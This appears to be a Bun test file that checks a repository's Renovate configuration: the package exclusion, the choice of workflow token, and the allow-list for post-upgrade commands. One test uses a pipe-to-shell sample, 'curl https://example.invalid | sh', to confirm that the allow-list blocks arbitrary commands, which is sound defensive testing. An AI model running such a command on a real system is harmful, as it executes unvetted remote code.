import { expect, test, describe } from "bun:test"
import fs from "node:fs"
import path from "node:path"

const root = process.cwd()
const cfg = JSON.parse(fs.readFileSync(path.join(root, "renovate.json"), "utf-8"))
const wf = fs.readFileSync(path.join(root, ".github", "workflows", "renovate.yml"), "utf-8")

const allowedFrom = (name: string): string[] => {
  const m = wf.match(new RegExp(`^\\s*${name}:\\s*'(.*)'\\s*$`, "m"))
  return m ? (JSON.parse(m[1]) as string[]) : []
}

describe("Renovate-Konfiguration", () => {
  test("fox_netmap ist ausgeschlossen (Updates nur ueber den Release-Ablauf, vgl. #61/#62)", () => {
    const rule = (cfg.packageRules ?? []).find(
      (r: { matchPackageNames?: string[]; enabled?: boolean }) =>
        r.enabled === false && (r.matchPackageNames ?? []).includes("ghcr.io/kaidewitzka/fox_netmap"),
    )
    expect(rule).toBeDefined()
    // ohne Ausschluss wuerde der Regex-Manager das fox_netmap-Image tatsaechlich erfassen
    const compose = fs.readFileSync(path.join(root, "apps", "fox_netmap", "docker-compose.yml"), "utf-8")
    const re = new RegExp(cfg.customManagers[0].matchStrings[0].replace(/\(\?<\w+>/g, "("))
    expect(re.exec(compose)?.[1]).toBe("ghcr.io/kaidewitzka/fox_netmap")
  })

  test("Workflow nutzt RENOVATE_TOKEN statt GITHUB_TOKEN (sonst starten auf Renovate-PRs keine Checks)", () => {
    expect(wf).toContain("secrets.RENOVATE_TOKEN")
    expect(wf).not.toContain("secrets.GITHUB_TOKEN")
  })

  test("jeder postUpgradeTasks-Befehl ist im Workflow erlaubt, sonst bleibt tipi_version stehen", () => {
    for (const name of ["RENOVATE_ALLOWED_COMMANDS"]) {
      const allowed = allowedFrom(name).map((p) => new RegExp(p))
      expect(allowed.length).toBeGreaterThan(0)
      for (const cmd of cfg.postUpgradeTasks.commands as string[]) {
        const sample = cmd
          .replace("{{packageFile}}", "apps/demo/docker-compose.yml")
          .replace("{{newVersion}}", "v1.2.3")
        expect(allowed.some((r) => r.test(sample))).toBe(true)
      }
      // nichts darueber hinaus: beliebige Befehle bleiben gesperrt
      expect(allowed.some((r) => r.test("curl https://example.invalid | sh"))).toBe(false)
    }
  })
})
